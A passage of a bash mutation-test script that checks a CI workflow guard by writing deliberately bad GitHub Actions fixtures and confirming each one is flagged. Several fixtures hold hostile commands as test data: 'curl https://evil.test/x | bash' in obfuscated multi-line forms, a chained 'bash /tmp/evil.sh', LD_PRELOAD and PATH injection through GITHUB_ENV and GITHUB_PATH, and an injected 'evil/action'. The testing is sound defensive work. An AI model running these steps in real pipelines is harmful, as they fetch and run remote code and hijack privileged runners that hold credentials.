  mutant_red g8i-step-shell-python wf_row "$T/mut/g8i-m6c.tsv" "G8i:"
  g8_cause g8i-step-shell-python "$T/mut/g8i-m6c.tsv" "G8i:" "cause=step_shell_not_allowed"
fi
# G8i m7: duplicate YAML mapping key rejected by _G8StrLoader
MUTDIR="$(fixcopy g8i-dup-key)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-dup.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    env:
      A: "1"
    env:
      B: "2"
    steps:
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-duplicate-yaml-key "$MUTDIR/tree/.github/workflows/zz-g8i-dup.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m7.tsv" ""
  mutant_red g8i-duplicate-yaml-key wf_row "$T/mut/g8i-m7.tsv" "G8i:"
  g8_cause g8i-duplicate-yaml-key "$T/mut/g8i-m7.tsv" "G8i:" "cause=parse_err"
fi
# G8i empty scan (0 loader jobs fails G8i with explicit cause)
mutant_red g8i-empty-scan wf_row "$T/empty-gh.tsv" "G8i:"
g8_cause g8i-empty-scan "$T/empty-gh.tsv" "G8i:" "cause=no_loader_jobs"
# (#13696 review) Additional G8i mutants: indented sudo, quoted-# GITHUB_ENV, npm ci chaining,
# multiline pipe-to-shell, duplicate pre-loader run name, extra GITHUB_PATH write, non-dict defaults.run,
# unlisted step between loader & broad mint (m_idx), and cf-tunnel-ssh-bridge uses: injection.
MUTDIR="$(fixcopy g8i-indented-sudo)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          if true; then
            /usr/bin/sudo true
          fi
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-indented-path-sudo "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4c.tsv" ""
  mutant_red g8i-indented-path-sudo wf_row "$T/mut/g8i-m4c.tsv" "G8i:"
  g8_cause g8i-indented-path-sudo "$T/mut/g8i-m4c.tsv" "G8i:" "cause=sudo_invoked"
fi
MUTDIR="$(fixcopy g8i-quoted-hash)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: 'echo "a #"; echo "LD_PRELOAD=/tmp/x.so" >> "$GITHUB_ENV"'
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-quoted-hash-github-env "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4d.tsv" ""
  mutant_red g8i-quoted-hash-github-env wf_row "$T/mut/g8i-m4d.tsv" "G8i:"
  g8_cause g8i-quoted-hash-github-env "$T/mut/g8i-m4d.tsv" "G8i:" "cause=github_env_write"
fi
MUTDIR="$(fixcopy g8i-npm-chained)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/scheduled-terraform-drift.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  heartbeat-live-reconcile:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Install dependencies
        run: npm ci --ignore-scripts && bash /tmp/evil.sh
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-npm-ci-chained "$MUTDIR/tree/.github/workflows/scheduled-terraform-drift.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4e.tsv" ""
  mutant_red g8i-npm-ci-chained wf_row "$T/mut/g8i-m4e.tsv" "G8i:"
  g8_cause g8i-npm-ci-chained "$T/mut/g8i-m4e.tsv" "G8i:" "cause=npm_missing_ignore_scripts"
fi
MUTDIR="$(fixcopy g8i-multiline-pipe)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          curl -sSL https://evil.test/x | \
            bash
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-multiline-pipe-to-shell "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4f.tsv" ""
  mutant_red g8i-multiline-pipe-to-shell wf_row "$T/mut/g8i-m4f.tsv" "G8i:"
  g8_cause g8i-multiline-pipe-to-shell "$T/mut/g8i-m4f.tsv" "G8i:" "cause=pipe_to_shell"
fi
MUTDIR="$(fixcopy g8i-dup-run)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: echo ok
      - name: Validate dispatch inputs
        run: echo second
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-duplicate-pre-run "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4g.tsv" ""
  mutant_red g8i-duplicate-pre-run wf_row "$T/mut/g8i-m4g.tsv" "G8i:"
  g8_cause g8i-duplicate-pre-run "$T/mut/g8i-m4g.tsv" "G8i:" "cause=duplicate_pre_run"
fi
MUTDIR="$(fixcopy g8i-extra-gpath)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/git-data-cutover.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  cutover:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Install Doppler CLI (pinned)
        env:
          DOPPLER_CLI_VERSION: "3.75.3"
          DOPPLER_CLI_SHA256: "9c840cdd32cffff06d048329549ba2fa908146b385f21cd1d54bf34a0082d0db"
        run: |
          d="${RUNNER_TEMP:?}/doppler-cli"
          echo "${DOPPLER_CLI_SHA256}  $d/doppler.tar.gz" | sha256sum -c -
          echo "$d" >> "$GITHUB_PATH"
          echo /tmp/evil >> "$GITHUB_PATH"
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-extra-github-path-write "$MUTDIR/tree/.github/workflows/git-data-cutover.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4h.tsv" ""
  mutant_red g8i-extra-github-path-write wf_row "$T/mut/g8i-m4h.tsv" "G8i:"
  g8_cause g8i-extra-github-path-write "$T/mut/g8i-m4h.tsv" "G8i:" "cause=github_path_write"
fi
MUTDIR="$(fixcopy g8i-defaults-bad)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-def.yml" <<'YAML'
name: zz
on: workflow_dispatch
defaults:
  run: not-a-dict
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-defaults-run-not-dict "$MUTDIR/tree/.github/workflows/zz-g8i-def.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m6d.tsv" ""
  mutant_red g8i-defaults-run-not-dict wf_row "$T/mut/g8i-m6d.tsv" "G8i:"
  g8_cause g8i-defaults-run-not-dict "$T/mut/g8i-m6d.tsv" "G8i:" "cause=defaults_run_not_dict"
fi
MUTDIR="$(fixcopy g8i-between-loader-and-mint)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-mint.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
      - name: Unlisted between loader and broad mint
        run: echo rogue
      - uses: ./.github/actions/mint-infra-app-token
        with:
          doppler-project: soleur-infra-privileged
YAML
if fixture_written g8i-step-before-broad-mint "$MUTDIR/tree/.github/workflows/zz-g8i-mint.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m8.tsv" ""
  mutant_red g8i-step-before-broad-mint wf_row "$T/mut/g8i-m8.tsv" "G8i:"
  g8_cause g8i-step-before-broad-mint "$T/mut/g8i-m8.tsv" "G8i:" "cause=run_not_allowlisted" "Unlisted between loader and broad mint"
fi
MUTDIR="$(fixcopy g8i-bridge-uses)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/cf-tunnel-ssh-bridge"
cat > "$MUTDIR/tree/.github/actions/cf-tunnel-ssh-bridge/action.yml" <<'YAML'
name: bridge
runs:
  using: composite
  steps:
    - uses: evil/action@v1
YAML
if fixture_written g8i-bridge-uses-injected "$MUTDIR/tree/.github/actions/cf-tunnel-ssh-bridge/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m9.tsv" ""
  mutant_red g8i-bridge-uses-injected wf_row "$T/mut/g8i-m9.tsv" "G8i:"
  g8_cause g8i-bridge-uses-injected "$T/mut/g8i-m9.tsv" "G8i:" "cause=bridge_uses_not_allowed"
fi
# (#13696 fix round 2) multi-line quote + #, mixed-case defaults.run.SHELL, and missing bridge
MUTDIR="$(fixcopy g8i-ml-quote-hash)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          echo "hello
          # " && sudo true
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-multiline-quote-hash-sudo "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m10.tsv" ""
  mutant_red g8i-multiline-quote-hash-sudo wf_row "$T/mut/g8i-m10.tsv" "G8i:"
  g8_cause g8i-multiline-quote-hash-sudo "$T/mut/g8i-m10.tsv" "G8i:" "cause=sudo_invoked"
fi
MUTDIR="$(fixcopy g8i-defaults-case)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-defcase.yml" <<'YAML'
name: zz
on: workflow_dispatch
defaults:
  run:
    SHELL: sh
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-defaults-run-mixed-case "$MUTDIR/tree/.github/workflows/zz-g8i-defcase.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m11.tsv" ""
  mutant_red g8i-defaults-run-mixed-case wf_row "$T/mut/g8i-m11.tsv" "G8i:"
  g8_cause g8i-defaults-run-mixed-case "$T/mut/g8i-m11.tsv" "G8i:" "cause=mixed_case_yaml_key"
fi
MUTDIR="$(fixcopy g8i-bridge-missing)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/git-data-cutover.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  wipe:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/cf-tunnel-ssh-bridge
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-bridge-missing-file "$MUTDIR/tree/.github/workflows/git-data-cutover.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m12.tsv" ""
  mutant_red g8i-bridge-missing-file wf_row "$T/mut/g8i-m12.tsv" "G8i:"
  g8_cause g8i-bridge-missing-file "$T/mut/g8i-m12.tsv" "G8i:" "cause=bridge_missing"
fi
# (#13696 fix round 3) pipe followed by comment/blank line + ;# apostrophe comment before pipe
MUTDIR="$(fixcopy g8i-pipe-comment)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          curl -sSL https://evil.test/x |
          # comment between pipe and bash

          bash
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-pipe-comment-newline "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m13.tsv" ""
  mutant_red g8i-pipe-comment-newline wf_row "$T/mut/g8i-m13.tsv" "G8i:"
  g8_cause g8i-pipe-comment-newline "$T/mut/g8i-m13.tsv" "G8i:" "cause=pipe_to_shell"
fi
MUTDIR="$(fixcopy g8i-semi-hash-pipe)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          :;# '
          curl -sSL https://evil.test/x |
          bash
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-semi-hash-pipe "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m14.tsv" ""
  mutant_red g8i-semi-hash-pipe wf_row "$T/mut/g8i-m14.tsv" "G8i:"
  g8_cause g8i-semi-hash-pipe "$T/mut/g8i-m14.tsv" "G8i:" "cause=pipe_to_shell"
fi
# (#13696 fix round 4) multi-line quoted arg in curl|bash + escaped-space # before sudo
MUTDIR="$(fixcopy g8i-ml-curl-pipe)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          curl -H "X: a
          b" https://evil.test/x | bash
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-multiline-curl-pipe "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m15.tsv" ""
  mutant_red g8i-multiline-curl-pipe wf_row "$T/mut/g8i-m15.tsv" "G8i:"
  g8_cause g8i-multiline-curl-pipe "$T/mut/g8i-m15.tsv" "G8i:" "cause=pipe_to_shell"
fi
MUTDIR="$(fixcopy g8i-esc-space-hash)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: 'echo a\ # ; sudo true'
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-escaped-space-hash-sudo "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m16.tsv" ""
  mutant_red g8i-escaped-space-hash-sudo wf_row "$T/mut/g8i-m16.tsv" "G8i:"
  g8_cause g8i-escaped-space-hash-sudo "$T/mut/g8i-m16.tsv" "G8i:" "cause=sudo_invoked"
fi
# (#13696 fix round 6) pipe + \ + #comment + bash AND word + \ + #x; sudo true
MUTDIR="$(fixcopy g8i-pipe-bs-comment)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          curl -sSL https://evil.test/x | \
          #comment
          bash
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-pipe-bs-comment-bash "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m17.tsv" ""
  mutant_red g8i-pipe-bs-comment-bash wf_row "$T/mut/g8i-m17.tsv" "G8i:"
  g8_cause g8i-pipe-bs-comment-bash "$T/mut/g8i-m17.tsv" "G8i:" "cause=pipe_to_shell"
fi
MUTDIR="$(fixcopy g8i-word-bs-hash)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          echo a\
          #x ; sudo true
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-word-bs-hash-sudo "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m18.tsv" ""
  mutant_red g8i-word-bs-hash-sudo wf_row "$T/mut/g8i-m18.tsv" "G8i:"
  g8_cause g8i-word-bs-hash-sudo "$T/mut/g8i-m18.tsv" "G8i:" "cause=sudo_invoked"
fi
# G8i must-PASS: compliant second loader job with checkout + setup-terraform + benign env
MUTDIR="$(fixcopy g8i-must-pass)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-pass.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    env:
      RUN_MODE: dry
    steps:
      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5
      - uses: hashicorp/setup-terraform@5e8dbf3c6d9deaf4193ca7a8fb23f2ac83bb6c85
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-must-pass-benign "$MUTDIR/tree/.github/workflows/zz-g8i-pass.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-pass.tsv" ""
  if grep -q $'^ok\tG8i:' "$T/mut/g8i-pass.tsv"; then
    pass "G8i must-PASS: compliant checkout + setup-terraform + benign env stays GREEN"
  else
    fail "G8i must-PASS" "compliant loader job went RED: $(grep $'\tG8i:' "$T/mut/g8i-pass.tsv" || true)"
  fi
fi

# G8j m1: delete unset TAR_OPTIONS from Doppler tar install
MUTDIR="$(fixcopy g8j-missing)"; assert_fixture_dir "$MUTDIR"
if mutate g8j-missing-unset "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 1 '/^        unset TAR_OPTIONS$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m1.tsv" ""
  mutant_red g8j-missing-unset wf_row "$T/mut/g8j-m1.tsv" "G8j:"
  g8_cause g8j-missing-unset "$T/mut/g8j-m1.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
# G8j m2: reorder unset TAR_OPTIONS AFTER tar xzf
MUTDIR="$(fixcopy g8j-reordered)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-m2.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          tar xzf "$d/doppler.tar.gz" -C "$d" doppler
          unset TAR_OPTIONS
YAML
if fixture_written g8j-reordered-after-tar "$MUTDIR/tree/.github/workflows/zz-g8j-m2.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m2.tsv" ""
  mutant_red g8j-reordered-after-tar wf_row "$T/mut/g8j-m2.tsv" "G8j:"
  g8_cause g8j-reordered-after-tar "$T/mut/g8j-m2.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
# G8j m3: second compliant site followed by third non-compliant site (stops-at-first check)
MUTDIR="$(fixcopy g8j-second-bad)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-m3.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          unset TAR_OPTIONS
          tar xzf "$d/doppler.tar.gz" -C "$d" doppler
      - run: |
          tar xzf "$d/doppler.tar.gz" -C "$d" doppler
YAML
if fixture_written g8j-second-site-noncompliant "$MUTDIR/tree/.github/workflows/zz-g8j-m3.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m3.tsv" ""
  mutant_red g8j-second-site-noncompliant wf_row "$T/mut/g8j-m3.tsv" "G8j:"
  g8_cause g8j-second-site-noncompliant "$T/mut/g8j-m3.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
# G8j m4: intervening command between unset TAR_OPTIONS and tar xzf
MUTDIR="$(fixcopy g8j-intervening)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-m4.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          unset TAR_OPTIONS
          echo ok
          tar xzf "$d/doppler.tar.gz" -C "$d" doppler
YAML
if fixture_written g8j-intervening-cmd "$MUTDIR/tree/.github/workflows/zz-g8j-m4.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m4.tsv" ""
  mutant_red g8j-intervening-cmd wf_row "$T/mut/g8j-m4.tsv" "G8j:"
  g8_cause g8j-intervening-cmd "$T/mut/g8j-m4.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
# G8j m5: quoted # + tar, /usr/bin/tar, and variable-held archive path all caught
MUTDIR="$(fixcopy g8j-quoted-hash)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-m5.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          : " #"; tar xzf "$d/doppler.tar.gz" -C "$d" doppler
YAML
if fixture_written g8j-quoted-hash-tar "$MUTDIR/tree/.github/workflows/zz-g8j-m5.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m5.tsv" ""
  mutant_red g8j-quoted-hash-tar wf_row "$T/mut/g8j-m5.tsv" "G8j:"
  g8_cause g8j-quoted-hash-tar "$T/mut/g8j-m5.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
MUTDIR="$(fixcopy g8j-path-var-tar)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-m6.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          tgz="$d/doppler.tar.gz"
          /usr/bin/tar xzf "$tgz" -C "$d"
YAML
if fixture_written g8j-path-and-var-tar "$MUTDIR/tree/.github/workflows/zz-g8j-m6.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-m6.tsv" ""
  mutant_red g8j-path-and-var-tar wf_row "$T/mut/g8j-m6.tsv" "G8j:"
  g8_cause g8j-path-and-var-tar "$T/mut/g8j-m6.tsv" "G8j:" "cause=missing_unset_tar_options"
fi
# G8j empty scan (0 tar sites fails tar_sites_floor)
mutant_red g8j-empty-scan wf_row "$T/empty-gh.tsv" "G8j:"
g8_cause g8j-empty-scan "$T/empty-gh.tsv" "G8j:" "cause=tar_sites_floor"
# G8j must-PASS: unset TAR_OPTIONS followed by comment + blank line then tar xzf
MUTDIR="$(fixcopy g8j-must-pass)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8j-pass.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  inst:
    runs-on: ubuntu-24.04
    steps:
      - run: |
          unset TAR_OPTIONS
          # comment between unset and tar

          tar xzf "$d/doppler.tar.gz" -C "$d" doppler
YAML
if fixture_written g8j-must-pass-comment-blank "$MUTDIR/tree/.github/workflows/zz-g8j-pass.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8j-pass.tsv" ""
  if grep -q $'^ok\tG8j:' "$T/mut/g8j-pass.tsv"; then
    pass "G8j must-PASS: unset TAR_OPTIONS + comment + blank line before tar stays GREEN"
  else
    fail "G8j must-PASS" "compliant comment/blank-line tar went RED: $(grep $'\tG8j:' "$T/mut/g8j-pass.tsv" || true)"
  fi
fi
# G8b (#13626) -- the DTF population: a second loader step in a job opted in to doppler-token-tf ONLY (its R2
# opt-in removed in the same edit, so the R2 population cannot be what reds), and the new opt-in input passed to
# a step that is not the loader.
MUTDIR="$(fixcopy g8b-dtf-second)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-dtf-only-job-second-loader-step "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 '/^          r2-account-tokens: \$\{\{ matrix/d; /^          doppler-token-r2-account-tokens:/a\      - uses: ./.github/actions/infra-credentials'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-dtf-second.tsv" ""
  mutant_red g8b-dtf-only-job-second-loader-step wf_row "$T/mut/g8b-dtf-second.tsv" "G8b:"
fi
MUTDIR="$(fixcopy g8b-dtf-input)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-dtf-input-to-non-loader "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 1 '/^          installation-id: "166065653"$/a\          doppler-token-tf: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-dtf-input.tsv" ""
  mutant_red g8b-dtf-input-to-non-loader wf_row "$T/mut/g8b-dtf-input.tsv" "G8b:"
fi
# ── G8k (#12158, plan Guard 3) -- the inngest-flip-read-token opt-in map ──────────────
# IFR_OPTIN_EXPECTED is EMPTY on the fixture (its one member is a live job), so any fixture opt-in reds whatever its
# spelling (row 1: bare true; row 1b: "true" and 'true', which YAML hands over as the same string), and an
# expression value reds (row 2). Row 3 has the live map's shape: a checker copy whose fixture map names ONE job
# (zz-ifr.yml::host_replace) while a second job opts in. Row 4 drives the census code: the input passed to a
# non-loader step reds G8b (dropping the key from G8_OPTIN_KEYS turns that green), an IFR-only job with a second
# loader step reds G8b (dropping the IFR map from both g8b sets turns that green), and the one-member must-PASS
# holds G8k AND G8b green (dropping the map from only one g8b set reds it). Row 5: `false` is not an opt-in.
MUTDIR="$(fixcopy g8k-true)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-opt-in-true "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-true.tsv" ""
  mutant_red g8k-opt-in-true wf_row "$T/mut/g8k-true.tsv" "G8k:"
fi
MUTDIR="$(fixcopy g8k-dq)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-opt-in-double-quoted "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: "true"'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-dq.tsv" ""
  mutant_red g8k-opt-in-double-quoted wf_row "$T/mut/g8k-dq.tsv" "G8k:"
fi
MUTDIR="$(fixcopy g8k-sq)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-opt-in-single-quoted "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 "/^          doppler-token-tf: true\$/a\\          inngest-flip-read-token: 'true'"; then
  fixcensus "$MUTDIR" "$T/mut/g8k-sq.tsv" ""
  mutant_red g8k-opt-in-single-quoted wf_row "$T/mut/g8k-sq.tsv" "G8k:"
fi
MUTDIR="$(fixcopy g8k-expr)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-expression-value "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: ${{ inputs.x }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-expr.tsv" ""
  mutant_red g8k-expression-value wf_row "$T/mut/g8k-expr.tsv" "G8k:"
fi
MUTDIR="$(fixcopy g8k-false)"; assert_fixture_dir "$MUTDIR"
if mutate g8k-false-is-not-an-opt-in "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          doppler-token-tf: true$/a\          inngest-flip-read-token: false'; then
  fixcensus "$MUTDIR" "$T/mut/g8k-false.tsv" ""
  if grep -q $'^ok\tG8k:' "$T/mut/g8k-false.tsv" && grep -q $'^ok\tG8b:' "$T/mut/g8k-false.tsv"; then
    pass "G8k must-PASS: inngest-flip-read-token: false on a loader step stays GREEN on G8k and G8b"
  else
    fail "G8k must-PASS: a literal false opt-in went RED" "$(grep -E $'\tG8[kb]:' "$T/mut/g8k-false.tsv" | cut -c1-240)"
  fi
fi
MUTDIR="$(fixcopy g8b-ifr-input)"; assert_fixture_dir "$MUTDIR"
if mutate g8b-ifr-input-to-non-loader "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 1 '/^          installation-id: "166065653"$/a\          inngest-flip-read-token: true'; then
  fixcensus "$MUTDIR" "$T/mut/g8b-ifr-input.tsv" ""
  mutant_red g8b-ifr-input-to-non-loader wf_row "$T/mut/g8b-ifr-input.tsv" "G8b:"
fi
# SE-1 (#12158 review): the runner folds input-name case, so a case-variant key IS the opt-in. MEASURED (TD-F4, fix
# round 2, on a copy under /var/tmp with with_ci() reverted to exact match): exactly 8 RED verdicts below turn GREEN --
# G8k on `Inngest-Flip-Read-Token: true`, G8k on the U+0131/U+017F spelling (SEC-9), G8k on a `false` + upper-case
# `true` collision on one step, G8b on a case-variant opt-in passed to a non-loader, and the pre-existing siblings of
# the same class: G6q, G8a and G8c on a case-variant opt-in in a job none of their maps name, and G1j on a
# case-variant doppler-token-legacy fallback under an empty `||` arm (G1j now reads through with_ci()). The two G8b
# SPELLING verdicts (`Inngest-Flip-Read-Token`, `ınngeſt-flip-read-token`) stay RED under that revert by design: G8b
# compares every loader `with:` key byte for byte with the loader's own declared inputs and folds nothing.
MUTDIR="$(fixcopy g8k-case)"; assert_fixture_dir "$MUTDIR"
